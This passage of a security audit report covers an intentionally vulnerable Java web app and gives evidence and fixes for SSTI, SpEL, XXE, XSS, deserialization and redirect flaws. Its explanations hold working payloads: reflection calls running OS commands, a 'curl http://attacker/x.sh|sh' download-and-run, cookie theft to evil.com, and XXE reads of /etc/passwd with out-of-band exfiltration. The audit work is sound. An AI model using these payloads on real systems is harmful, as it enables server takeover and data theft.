- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The attacker-controlled `template` query parameter is passed directly into `Velocity.evaluate()`, which parses and executes it as a Velocity template. Velocity's template language supports reflection, so an unauthenticated attacker can send a request such as:
`GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22open%20-a%20Calculator%22)`
which walks the reflection API (`getClass()` → `forName("java.lang.Runtime")` → `getMethod("getRuntime")` → `exec(...)`) to execute arbitrary operating-system commands on the server. This is full unauthenticated remote code execution: the attacker can run arbitrary commands with the privileges of the application (reverse shell, data exfiltration, file tampering). The fix, as noted in the code's own comment, is to avoid `Velocity.evaluate()` with user-supplied template content entirely; templates must never originate from user input.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The HTTP request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated. Since no evaluation context is supplied, SpEL defaults to a `StandardEvaluationContext`, which permits type references, constructor invocation, and arbitrary method calls. An attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id > /tmp/pwn'})` (or any other command) and the expression is evaluated server-side, resulting in unauthenticated remote code execution with the privileges of the application process. This is a full server compromise.

### [CRITICAL] SpEL Injection via TemplateParserContext leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used, the template is built entirely from attacker-controlled input, and the expression is evaluated against an explicitly created `StandardEvaluationContext`, which enables type references and arbitrary method invocation. An attacker wraps the payload in the template delimiters, e.g. `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('curl http://attacker/x.sh|sh')}`, and the code inside `#{...}` is executed on the server. This yields unauthenticated remote code execution and complete compromise of the host. The only safe pattern in this file is the `/spel/sec` endpoint, which restricts evaluation with `SimpleEvaluationContext.forReadOnlyDataBinding()`.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via Spring "redirect:" prefix with user-controlled URL
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly to the Spring `redirect:` view name without any validation (unlike the whitelisted `sendRedirect/sec` endpoint in the same file). An attacker can craft a link such as `http://<victim-app>/urlRedirect/redirect?url=https://evil.example/phish` and any user clicking it is redirected to an attacker-controlled domain. Because the redirect originates from the trusted application domain, it can be abused for phishing, delivering malware, or stealing OAuth/SSO tokens when the endpoint is used as a legitimate redirect target. Impact: users are lured to malicious sites under the appearance of a legitimate application URL.

### [MEDIUM] Open Redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` request parameter is written into the HTTP `Location` header with a 301 status and no validation. A request to `/urlRedirect/setHeader?url=https://evil.example` makes the server respond with `Location: https://evil.example`, redirecting victims to an arbitrary external site. Since 301 responses are aggressively cached by browsers and proxies, the malicious redirect can persist even after the vulnerability is fixed. This enables phishing campaigns that appear to originate from the trusted application domain.

### [MEDIUM] Open Redirect via sendRedirect with unvalidated user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with the attacker-supplied `url` parameter without checking it against a whitelist (the secure variant `sendRedirect/sec` at line 86 shows the intended `SecurityUtil.checkURL()` validation, which is absent here). An attacker can send victims a link like `http://<victim-app>/urlRedirect/sendRedirect?url=https://evil.example/steal-creds`, and the application issues a 302 to the attacker's site. This can be used for phishing, redirecting users to exploit kits, or abusing the application as a redirector to bypass URL-based reputation filters.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The attacker-supplied request parameter `xss` is returned verbatim in the HTTP response body without any HTML encoding or output escaping. An attacker can craft a URL such as `/xss/reflect?xss=<script>document.location='https://evil.com/?c='+document.cookie</script>` and send it to a victim. When the victim's browser renders the response, the injected JavaScript executes in the context of the application's origin, allowing the attacker to steal session cookies, perform actions on behalf of the victim, or defraud/phish them. The `safe` endpoint in the same file shows the correct pattern (HTML-encoding via `encode()`), which is entirely absent here.

### [HIGH] Stored XSS via attacker-controlled cookie in `/xss/stored/store` and `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:43-44` (sink: `:57-58`)
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
...
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `store` endpoint persists raw, unvalidated user input into the `xss` cookie, and the `show` endpoint later returns the cookie value verbatim in the response without output encoding. An attacker first sends the victim (or themselves, if the cookie can be planted in a shared browser or set via a subdomain/cookie-injection vector) to `/xss/stored/store?xss=<script>fetch('https://evil.com/'+document.cookie)</script>`, then any user who visits `/xss/stored/show` has the payload executed in their browser under the application's origin. Because the payload is persisted in the cookie rather than the URL, it fires on every visit to the `show` endpoint — a stored XSS that enables session hijacking, credential theft, and malicious actions on behalf of every affected user. Both the input at step 1 and the output at step 2 lack any sanitization (contrast with the `encode()` helper used by `/xss/safe`).

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream Insecure Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```java
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The controller reads attacker-controlled XML from the request body and deserializes it with XStream configured with `AnyTypePermission.ANY`, which disables all type restrictions. An attacker can POST a crafted XML payload (with `Content-Type: application/xml`) that instantiates arbitrary classes on the application classpath, such as `java.lang.ProcessBuilder`, `java.io.FileOutputStream`, or known gadget chains (e.g., via Commons-Collections, C3P0, etc.). This enables arbitrary command execution, file write, or SSRF, resulting in full remote code execution on the server. The fix would be to remove `AnyTypePermission.ANY` and instead use XStream's security framework to whitelist only the specific types that need to be deserialized (e.g., `xstream.allowTypes(new String[]{"org.joychou.dao.User"})`), and upgrade XStream to a patched version.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader endpoint (external entities not disabled)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` created by `XMLReaderFactory.createXMLReader()` is used with default settings, leaving external general/parameter entities and DOCTYPE declarations enabled. An attacker POSTs XML such as `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` to `/xxe/xmlReader/vuln`. The parser resolves the entity, allowing arbitrary local file read and SSRF (e.g., `http://169.254.169.254/` cloud metadata), including out-of-band exfiltration via external DTDs.

### [HIGH] XXE in JDOM SAXBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated without disabling DTDs/external entities. A request to `/xxe/SAXBuilder/vuln` with a DOCTYPE defining external entities lets the attacker read local files (e.g., `file:///etc/passwd`, application configuration files with credentials) or perform SSRF against internal services, exfiltrating data out-of-band through attacker-controlled DTDs.

### [HIGH] XXE in dom4j SAXReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` is used with default (permissive) parser features on attacker-supplied body. Posting a crafted XML with external entity definitions to `/xxe/SAXReader/vuln` results in entity resolution: arbitrary file disclosure from the server and internal network requests (SSRF), with OOB exfiltration possible via parameter entities.

### [HIGH] XXE in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` defaults do not disable external entities or DOCTYPE. An attacker posts entity-laden XML to `/xxe/SAXParser/vuln`; the parser fetches external references, enabling local file read and SSRF against the application server's host and internal network.

### [HIGH] XXE in Apache Commons Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` wraps a default SAX parser without hardening features. A crafted XML payload posted to `/xxe/Digester/vuln` with `<!ENTITY x SYSTEM "file:///etc/passwd">` causes the underlying parser to resolve external entities, allowing arbitrary file disclosure and SSRF (including internal service probing and OOB data exfiltration).

### [HIGH] XXE with response echo in DocumentBuilder endpoint (non-blind file read)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The default `DocumentBuilderFactory` resolves external entities, and the parsed node text is returned directly in the HTTP response. An attacker sends `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><a>&x;</a></r>` to `/xxe/DocumentBuilder/vuln` and receives the file contents in the response body — a trivially exploitable, non-blind XXE giving arbitrary local file read (credentials, source code, private keys) and SSRF. Additionally, `return e.toString()` (line 259) leaks parser exception details to the client.

### [HIGH] XInclude attack in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:293`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is explicitly enabled on attacker-controlled XML without restricting the URLs that may be included. A payload like `<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>` posted to `/xxe/DocumentBuilder/xinclude/vuln` makes the parser inline the local file's contents into the document, enabling local file disclosure and internal SSRF.

### [HIGH] XXE in XMLReader endpoint derived from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:350`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from an unhardened `SAXParserFactory` keeps DOCTYPE and external entity processing enabled. Posting XML with external entity declarations to `/xxe/XMLReader/vuln` triggers resolution of `file://` and `http://` URIs, yielding arbitrary file read on the server and SSRF into the internal network, with out-of-band exfiltration possible.

### [HIGH] XXE in dom4j DocumentHelper endpoint (dom4j < 2.1.1)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText()` parses attacker-supplied XML with dom4j's default settings, which (in dom4j versions below 2.1.1, as noted in the code comment stating the fix requires upgrading to 2.1.1+) resolve external entities. A request to `/xxe/DocumentHelper/vuln` with a DOCTYPE/ENTITY payload allows arbitrary local file read and SSRF from the application server.

### [HIGH] XXE via Spring Data XMLBeam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload` interface (`UserPayload` with `@XBRead("//userName")`) causes XMLBeam to parse the request body as XML. With the vulnerable xmlbeam/Spring Data Commons versions referenced by CVE-2018-1259, the underlying parser does not disable external entities. An attacker posts XML with an external entity to `/xxe/xmlbeam/vuln`; the resolved entity content is reflected in the `userName` field of the response ("hello, ...!"), giving a non-blind XXE that reads arbitrary local files and performs SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint `POST /ooxml/readxlsx` parses an attacker-controlled multipart file directly with `XSSFWorkbook`. An `.xlsx` file is a ZIP archive of XML parts; when POI (versions ≤ 3.10, as documented in the class's own header comment) parses these XML parts (e.g., `[Content_Types].xml`), the underlying XML parser is instantiated with default settings that do not disable DTDs or external entity resolution. An attacker crafts a malicious `.xlsx` whose XML part declares an external entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL. During parsing, the entity is resolved, giving arbitrary local file read and SSRF from the server; data can be exfiltrated out-of-band because the parser makes attacker-directed network/file requests. The endpoint has no authentication or file-type validation shown, so any unauthenticated user can trigger it. Additionally, POI versions ≤ 3.14 are noted in the same comment as vulnerable to a decompression DoS (zip bomb) through this same unbounded parsing of user-supplied archives. The fix is to use POI ≥ 3.15 (or explicitly harden the parser by disabling DTDs/external entities) and to validate/restrict uploaded file content.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes an attacker-controlled uploaded file directly into `com.monitorjbl.xlsx.StreamingReader#open()`. An XLSX file is a ZIP archive of XML documents, and xlsx-streamer versions prior to 2.1.0 parse those XML parts (e.g., `xl/workbook.xml`, `xl/sharedStrings.xml`) with a SAX parser that has external entity resolution enabled. An attacker crafts a malicious `.xlsx` whose internal XML contains a DTD such as `<!DOCTYPE workbook [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` (or an `http://` URL) and uploads it to `POST /xlsx-streamer/readxlsx`. The server-side parser then resolves the entity, giving arbitrary local file disclosure, SSRF against internal network services, and denial-of-service via entity expansion ("billion laughs"). Since the endpoint has no authentication/authorization and the parsed content is discarded, exploitation is blind; exfiltration is achieved out-of-band (e.g., `<!ENTITY xxe SYSTEM "http://attacker.com/?data=...">`) or via error-based techniques. The code comments themselves confirm the vulnerable library usage ("xlsx-streamer xxe vuln code", fixed in xlsx-streamer 2.1.0+). Remediation: upgrade xlsx-streamer to ≥ 2.1.0 (or configure POI/ SAX parsers with `disallow-doctype-decl` / external entities disabled) and restrict file uploads to authenticated users.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The usernames and passwords for both accounts, including the privileged `ADMIN` account, are hardcoded directly in source code in plaintext with no `PasswordEncoder`. Anyone with access to the repository, build artifacts, or decompiled binaries obtains valid administrative credentials, and the passwords cannot be rotated without a code change and redeployment. An attacker who authenticates as `admin` gains the `ADMIN` role for the entire application.

### [MEDIUM] CSRF protection disabled by default (opt-in, method-limited matcher)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53-56`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
// return false表示不校验csrf
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The `requireCsrfProtectionMatcher` returns `false` (i.e., no CSRF validation) unless the `joychou.security.csrf.enabled` property is explicitly set to `true`; the field defaults to `false`, so the entire application runs with CSRF protection effectively off. In that state, an attacker page can silently forge state-changing POST requests (fund transfers, password/email changes, admin actions) using the victim's ambient session cookie. Additionally, even when enabled, only the HTTP methods listed in `joychou.security.csrf.method` (default `POST`) are checked, so any state-changing operation reachable via GET/PUT/DELETE is never CSRF-protected.

### [MEDIUM] Authorization deny rule based on case-sensitive regex can be bypassed (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-178
- **Evidence**:
```
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The `denyAll` access control relies on `RegexRequestMatcher`, which performs case-sensitive matching, while servlet containers/routing layers may dispatch URLs case-insensitively (e.g., Tomcat serving resources on case-insensitive filesystems, or fronting proxies). A request for `/BLACK_PATH` or `/Black_Path` does not match the lowercase regex, so the deny rule is skipped and the request falls through to `.anyRequest().authenticated()`, allowing an authenticated (or, in case-insensitive routing setups, unauthenticated) attacker to reach a path that is intended to be blocked for everyone. The code comment itself identifies this as the vulnerable pattern of Spring Security CVE-2022-22978.

## src/main/resources/logback-online.xml

### [LOW] JMX Configurator exposed in production logging configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-749
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The production ("online") configuration registers Logback's `JMXConfigurator` MBean. If the JVM is started with a JMX agent (e.g., `-Dcom.sun.management.jmxremote.port=...`, a common monitoring setup), this MBean exposes management operations such as `setLoggerLevel` and `reloadByURL`. An attacker who can reach the JMX port (frequently left exposed on an internal network, sometimes without strong authentication) can silently disable or raise log levels to erase forensic evidence, or invoke `reloadByURL` to make the server fetch and apply an attacker-controlled Logback configuration from a remote URL (SSRF against internal hosts, plus tampering with runtime logging behavior). The impact is configuration manipulation and anti-forensics rather than direct code execution, so severity is LOW; removing `<jmxConfigurator/>` from the production config (or strictly restricting JMX access) eliminates the exposure.
